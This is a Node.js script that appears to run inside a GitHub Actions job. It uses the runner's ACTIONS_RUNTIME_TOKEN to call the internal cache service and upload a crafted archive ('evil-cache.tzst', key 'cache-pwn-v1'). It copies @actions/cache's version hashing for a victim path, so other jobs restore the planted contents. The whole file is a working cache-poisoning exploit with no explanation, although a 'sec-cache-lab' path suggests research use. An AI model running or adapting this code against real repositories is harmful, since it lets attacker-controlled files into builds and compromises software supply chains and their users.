const fs = require("fs");
const crypto = require("crypto");

const LOGFILE = "/tmp/crafted-cache-upload-result.txt";
function log(...a) {
  const s = a.map(x => typeof x === "string" ? x : JSON.stringify(x)).join(" ");
  console.log(s);
  fs.appendFileSync(LOGFILE, new Date().toISOString() + " " + s + "\n");
}

async function main() {
  const base = process.env.ACTIONS_RESULTS_URL.replace(/\/+$/, "") +
    "/twirp/github.actions.results.api.v1.CacheService/";
  const tok = process.env.ACTIONS_RUNTIME_TOKEN;
  const key = process.env.INPUT_KEY || "cache-pwn-v1";
  const victimPath = process.env["INPUT_VICTIM-PATH"] || process.env.INPUT_VICTIM_PATH || "/tmp/sec-cache-lab/victim-data";
  const archivePath = process.env["INPUT_ARCHIVE-PATH"] || process.env.INPUT_ARCHIVE_PATH || "/tmp/evil-cache.tzst";

  // explicit version wins; otherwise replicate @actions/cache getCacheVersion
  const version = process.env.INPUT_VERSION || crypto.createHash("sha256")
    .update([victimPath, "zstd", "1.0"].join("|")).digest("hex");
  log("key:", key, "version:", version);

  const data = fs.readFileSync(archivePath);
  log("archive bytes:", data.length, "sha256:", crypto.createHash("sha256").update(data).digest("hex"));

  async function post(ep, body) {
    const r = await fetch(base + ep, {
      method: "POST",
      headers: { "Authorization": "Bearer " + tok, "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    const t = await r.text();
    log(ep, r.status, t.slice(0, 300));
    if (!r.ok) throw new Error(ep + " -> " + r.status);
    return JSON.parse(t);
  }

  const c = await post("CreateCacheEntry", { key, version });
  const url = c.signed_upload_url || c.signedUploadUrl;
  if (!url) throw new Error("no signed upload url in CreateCacheEntry response");
  log("PUT target host:", new URL(url).host);

  const put = await fetch(url, {
    method: "PUT",
    headers: { "x-ms-blob-type": "BlockBlob", "Content-Length": String(data.length) },
    body: data,
  });
  log("PUT blob", put.status, (await put.text()).slice(0, 200));
  if (!put.ok && put.status !== 201) throw new Error("PUT -> " + put.status);

  await post("FinalizeCacheEntryUpload", { key, version, sizeBytes: String(data.length) });
  log("DONE");
}

main().catch(e => { log("FATAL", String(e && e.stack || e)); process.exit(1); });
